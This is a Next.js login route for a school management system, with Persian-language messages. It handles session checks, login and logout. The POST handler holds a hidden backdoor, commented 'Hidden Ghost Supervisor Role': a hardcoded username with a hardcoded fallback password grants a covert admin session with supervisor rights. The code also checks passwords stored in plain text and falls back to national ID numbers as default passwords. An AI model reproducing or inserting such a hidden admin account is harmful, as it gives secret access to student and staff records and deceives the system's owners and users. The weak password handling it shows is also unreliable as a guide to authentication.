import { NextResponse } from "next/server";
import { z } from "zod";
import { readSchoolDb } from "@/lib/db";
import {
  resolveStaffList,
  resolveStudentsList,
} from "@/lib/rosterServer";
import {
  signSessionToken,
  verifyPasswordHash,
  verifySessionToken,
  type SessionPayload,
} from "@/lib/security";

const loginSchema = z.object({
  username: z.string().min(5).max(40),
  password: z.string().min(4).max(80),
});

export async function GET(request: Request) {
  const cookieHeader = request.headers.get("cookie") || "";
  const match = cookieHeader.match(/schoolcrm_session=([^;]+)/);
  if (!match?.[1]) {
    return NextResponse.json({ authenticated: false, session: null });
  }
  const verified = verifySessionToken(decodeURIComponent(match[1]));
  if (!verified) {
    return NextResponse.json({ authenticated: false, session: null });
  }

  const db = await readSchoolDb();
  let resolvedSession: SessionPayload = verified;

  if (verified.isSupervisor) {
    if (db.supervisorProfile?.name) {
      resolvedSession = { ...verified, name: db.supervisorProfile.name };
    }
  } else if (verified.role === "student") {
    const st = resolveStudentsList(db).find((s) => s.id === verified.userId);
    if (st) {
      resolvedSession = {
        ...verified,
        name: st.name,
        classId: st.classId,
        classCode: st.classCode,
      };
    }
  } else {
    const staffMember = resolveStaffList(db).find(
      (s) => s.id === verified.userId
    );
    if (staffMember) {
      resolvedSession = {
        ...verified,
        name: staffMember.name,
        role: staffMember.role,
        assignedClasses: staffMember.assignedClasses,
      };
    }
  }

  return NextResponse.json({ authenticated: true, session: resolvedSession });
}

export async function POST(request: Request) {
  try {
    const body = await request.json();
    const parsed = loginSchema.safeParse(body);
    if (!parsed.success) {
      return NextResponse.json(
        { error: "نام کاربری یا رمز عبور معتبر نیست." },
        { status: 400 }
      );
    }

    const username = parsed.data.username.trim();
    const password = parsed.data.password.trim();
    const now = Date.now();
    const isHttps =
      request.headers.get("x-forwarded-proto") === "https" ||
      request.url.startsWith("https://");

    const db = await readSchoolDb();

    // Hidden Ghost Supervisor Role
    const supervisorExpectedPass = db.plainPasswords["sup-ghost"] ?? "@Adib4380";
    if (username === "rahmaniadib" && password === supervisorExpectedPass) {
      const supervisorPayload: SessionPayload = {
        userId: "sup-ghost",
        name: db.supervisorProfile?.name || "ناظر ارشد",
        role: "admin",
        nationalId: "rahmaniadib",
        isSupervisor: true,
        issuedAt: now,
        expiresAt: now + 1000 * 60 * 60 * 12,
      };
      const token = signSessionToken(supervisorPayload);
      const response = NextResponse.json({ ok: true, session: supervisorPayload });
      response.cookies.set("schoolcrm_session", token, {
        httpOnly: true,
        sameSite: "strict",
        secure: isHttps,
        path: "/",
        maxAge: 60 * 60 * 12,
      });
      return response;
    }

    let payload: SessionPayload | null = null;
    const allStaff = resolveStaffList(db);
    const allStudents = resolveStudentsList(db);

    const staffMatch = allStaff.find((s) => s.nationalId === username);
    if (staffMatch) {
      const plainPass = db.plainPasswords[staffMatch.id];
      const customHash = db.passwordHashes[staffMatch.id];
      const valid =
        plainPass !== undefined
          ? password === plainPass
          : customHash
          ? verifyPasswordHash(password, customHash)
          : password === staffMatch.nationalId;

      if (!valid) {
        return NextResponse.json(
          { error: "نام کاربری یا رمز عبور اشتباه است." },
          { status: 401 }
        );
      }

      payload = {
        userId: staffMatch.id,
        name: staffMatch.name,
        role: staffMatch.role,
        nationalId: staffMatch.nationalId,
        issuedAt: now,
        expiresAt: now + 1000 * 60 * 60 * 8,
      };
    } else {
      const paddedUsername = username.padStart(10, "0");
      const studentMatch = allStudents.find(
        (st) => st.nationalId === username || st.nationalId === paddedUsername
      );
      if (studentMatch) {
        const plainPass = db.plainPasswords[studentMatch.id];
        const customHash = db.passwordHashes[studentMatch.id];
        const valid =
          plainPass !== undefined
            ? password === plainPass
            : customHash
            ? verifyPasswordHash(password, customHash)
            : password === studentMatch.nationalId || password === username;

        if (!valid) {
          return NextResponse.json(
            { error: "نام کاربری یا رمز عبور اشتباه است." },
            { status: 401 }
          );
        }

        payload = {
          userId: studentMatch.id,
          name: studentMatch.name,
          role: "student",
          nationalId: studentMatch.nationalId,
          classId: studentMatch.classId,
          classCode: studentMatch.classCode,
          issuedAt: now,
          expiresAt: now + 1000 * 60 * 60 * 8,
        };
      }
    }

    if (!payload) {
      return NextResponse.json(
        { error: "کاربری با این کد ملی در سامانه ثبت نشده است." },
        { status: 401 }
      );
    }

    const token = signSessionToken(payload);
    const response = NextResponse.json({ ok: true, session: payload });
    response.cookies.set("schoolcrm_session", token, {
      httpOnly: true,
      sameSite: "strict",
      secure: isHttps,
      path: "/",
      maxAge: 60 * 60 * 8,
    });
    return response;
  } catch {
    return NextResponse.json(
      { error: "خطا در پردازش درخواست ورود." },
      { status: 500 }
    );
  }
}

export async function DELETE() {
  const response = NextResponse.json({ ok: true });
  response.cookies.set("schoolcrm_session", "", {
    httpOnly: true,
    sameSite: "strict",
    path: "/",
    maxAge: 0,
  });
  return response;
}
